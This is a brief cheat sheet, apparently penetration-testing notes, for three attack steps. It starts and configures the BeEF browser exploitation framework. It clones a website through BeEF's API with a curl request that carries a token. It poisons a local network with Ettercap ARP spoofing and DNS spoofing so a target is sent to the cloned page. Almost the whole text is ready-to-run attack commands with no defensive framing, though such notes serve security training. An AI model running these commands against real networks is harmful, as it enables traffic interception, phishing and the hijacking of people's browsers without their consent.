* BeEF
  * cd /usr/share/beef-xss
  * run ./beef start
  * If API Fire ERROR: sudo vi /usr/share/beef-xss/config.yaml 
Go to the bottom of the file and change the Requester and XSSRays Extensions to "false"
  * Connect using 127.0.0.1
* Change BeEF port: sudo vi /usr/share/beef-xss/config.yaml 
* Site Cloning
  * Use curl and BeEF token
  * EX: curl -H "Content-Type: application/json; charset=UTF-8" -d '{"url":"http://blog.beefproject.com", "mount":"/"}' -X POST http://192.168.192.10/api/seng/clone_page?token=5819ee1a65ee4d11da4f6832bec250e
* Ettercap
  * echo "blog.beefproject.com A 192.168.192.10" >> /etc/ettercap/etter.dns
  * ettercap -M arp:remote -P dns_spoof -q -T /GATEWAY// /TARGET//
